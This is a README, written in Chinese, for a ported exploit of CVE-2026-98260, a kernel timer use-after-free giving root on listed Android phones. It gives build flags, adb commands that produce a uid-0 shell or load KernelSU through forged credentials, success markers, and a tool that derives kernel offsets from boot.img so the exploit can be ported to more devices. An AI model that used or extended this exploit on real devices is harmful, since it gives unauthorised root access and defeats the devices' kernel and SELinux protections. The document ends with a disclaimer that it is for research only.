# CVE-2026-98260 Timer LPE

CVE-2026-98260 POSIX CPU timer UAF 提权移植。单个二进制通过运行时匹配 `/proc/version` 自动适配下列内核：

| 内核 | 设备 |
| --- | --- |
| `6.12.69-android16-6-g242e1a07f878-ab15865446-4k` | OnePlus PLZ110（SM8850） |
| `6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k` | OnePlus PKX110（SM8750） |
| `6.6.118-android15-8-gb1422e39c313-abogki552867473-4k` | 一加 13T（PKX110，17.0.1.201） |
| `6.6.118-android15-8-ga812a1946391-abogki576098434-4k` | 荣耀 Magic V5（MBH-LGRP1-CHN 11.0.0.117 SP5） |
| `6.1.157-android14-11-o-ga8ed1c96e9fd` | OPPO Find X7（天玑 9300 / Dimensity 9300） |
| `6.1.157-android14-11-o-g2d576b643492` | OPPO Find X7（天玑 9300 / Dimensity 9300） |
| `6.1.157-android14-11-g5655d633b31a-mi` | Xiaomi MIX Fold 4 / goku（SM8650） |

两条链：

- `timer`：真实 cred 零写 → `uid=0`、`u:r:shell:s0`（shell 域 root，bset caps）
- `timer fake`：fake cred（full caps）→ 安装版 KernelSU `libksud.so` late-load

## 状态

| 路径                                     | 结果                                                              |
| ---------------------------------------- | ----------------------------------------------------------------- |
| real cred 零写 + `setuid(0)` + `exec sh` | `uid=0`、`u:r:shell:s0`、`ROOT_SHELL_OK`                          |
| fake cred + `ksud late-load`             | 安装版 `libksud.so`（uapi 6）、`KSU_LOADED`、`su` 为 `u:r:ksu:s0` |

## 环境

- 启动身份：adb/shell（uid 2000，`u:r:shell:s0`），可读 tracefs 与 `/proc/slabinfo`
- KernelSU manager 已安装（`me.weishu.kernelsu`）时，`fake` 会自动使用其 `lib/arm64/libksud.so`

## 构建

NDK 28.2（aarch64，API 35）：

```sh
cd timer
NDK=~/Android/Sdk/ndk/28.2.13676358/toolchains/llvm/prebuilt/linux-x86_64/bin
$NDK/aarch64-linux-android35-clang -O2 -std=gnu11 -static \
    -fno-stack-protector -fno-pic -I. \
    -ffunction-sections -fdata-sections timer.c -o timer \
    -Wl,--gc-sections -Wl,-s -Wl,--build-id=none \
    -Wl,-z,norelro -pthread
```

## 使用

```sh
adb push timer /data/local/tmp/timer
adb shell chmod 755 /data/local/tmp/timer

# 诊断
adb shell /data/local/tmp/timer ids     # 探测 tracefs page event id
adb shell /data/local/tmp/timer leak    # 只做 base/cred/task 泄漏，不触发 UAF

# uid-0 shell（真实 cred）
adb shell /data/local/tmp/timer         # id + context + ROOT_SHELL_OK
adb shell /data/local/tmp/timer shell   # 交互 sh

# KernelSU（fake cred + 安装版 ksud）—— 前台运行，日志实时显示
adb shell /data/local/tmp/timer fake
# 看到 "[!] fake cred page held; reboot to clean" 后即可直接关闭终端
# （park 时已忽略 SIGHUP/SIGINT/SIGTERM，进程继续持有 fake cred 页，不会被 Ctrl-C/断开误杀）

# 若仍需在设备侧留存日志（同时实时显示）：
adb shell 'cd /data/local/tmp && ./timer fake 2>&1 | tee timer.log'
```

`fake` 成功标志：

```text
[ksu] ksud=.../lib/arm64/libksud.so version=ksud 3.3.1-24-g528bafc5 (uapi: 6)
KSU_LOADED
kernelsu ... Live
```

```sh
adb shell /system/bin/su -c id   # uid=0 ... context=u:r:ksu:s0
```

## 安全

- 失败 state 会 **park 并持有 zombie**；不要 kill，重启是唯一安全清理
- `fake` 成功后父进程也会 park，用 socket 持有 fake cred 页
- 触发 UAF 后不要对 parked 进程 `timeout`/`kill`，否则 init 回收 stale node 可能 panic
- `park_forever()` 会忽略 `SIGHUP`/`SIGINT`/`SIGQUIT`/`SIGTERM`/`SIGPIPE`，因此前台运行时可安全地用 Ctrl-C 或关闭 adb 终端脱开；真正终止只能靠 `SIGKILL`（或重启）
- 硬重启后 ksu root 消失，使用 KernelSU 模拟软重启不会导致 ksu root 消失

## 目录

```text
timer/timer.c      exploit 主体
timer/profiles.h   各内核配置（kprofiles[] 表）
timer/timer        静态产物（不纳入版本控制）
tools/*.c          移植诊断源码
tools/bootprofile.rs  boot.img -> kprofile 一键推导工具（Rust，零依赖）
```

## 目标与移植

所有内核相关常量集中管理在 `timer/profiles.h` 的 `kprofiles[]` 表：`do_timer_create`/`copy_process` call site、`selinux_state`、`panic_on_warn`、cred/task 布局偏移与尺寸、`init_*` 符号、KernelSU KMI 字符串。运行时通过 `/proc/version` 匹配选择对应 profile；cred 布局差异（6.1 的 4 字节 usage vs 6.6/6.12 的 8 字节 usage）与 fake 链是否需要额外 `fake_sgid_euid` 修复也由 profile 标志（`cred_compact` / `need_sgid_euid_fix`）控制。

换内核时用设备的 boot.img/BTF/kallsyms 重新推导常量，新增一行 profile 即可；`tools/` 下的文件用于核对 call site、raw record、timer 泄漏与 8 KiB AF_UNIX 回收通道。

`tools/bootprofile.rs` 把上述推导自动化，零外部依赖：

```sh
rustc -O tools/bootprofile.rs -o /tmp/bootprofile
/tmp/bootprofile /path/to/boot.img --name "设备型号"
```

标准输出是可直接粘贴进 `kprofiles[]` 的 profile 块，标准错误打印版本、kallsyms/BTF 表位置和 call site 供核对。支持未压缩 ARM64 Image 与 legacy LZ4 帧压缩的内核：6.6（荣耀 Magic V5、一加 13T）与 6.1（OPPO Find X7）均已用真机 boot.img 验证，输出常量与 `profiles.h` 中现有条目逐字段一致；6.12 为兼容分支。

## 开源与许可

本项目为开源项目，采用 [MIT License](LICENSE)。借鉴自以下开源项目（各保留其原始许可）：

- `woshigenm/CVE-2026-98260`（MIT）：trigger、real-cred 零写、fake cred/KSU 思路
- `YuKongA/CVE-2026-98260`（MIT）：per-build 常量集中管理、运行时按内核版本匹配的同类移植
- `ghostlock-app`：KernelSU late-load 最终阶段
- 其他 CVE-2026-98260 移植项目：order-1 回收与触发时序

> 免责声明：本项目仅供安全研究与授权测试使用，请勿用于非法用途。
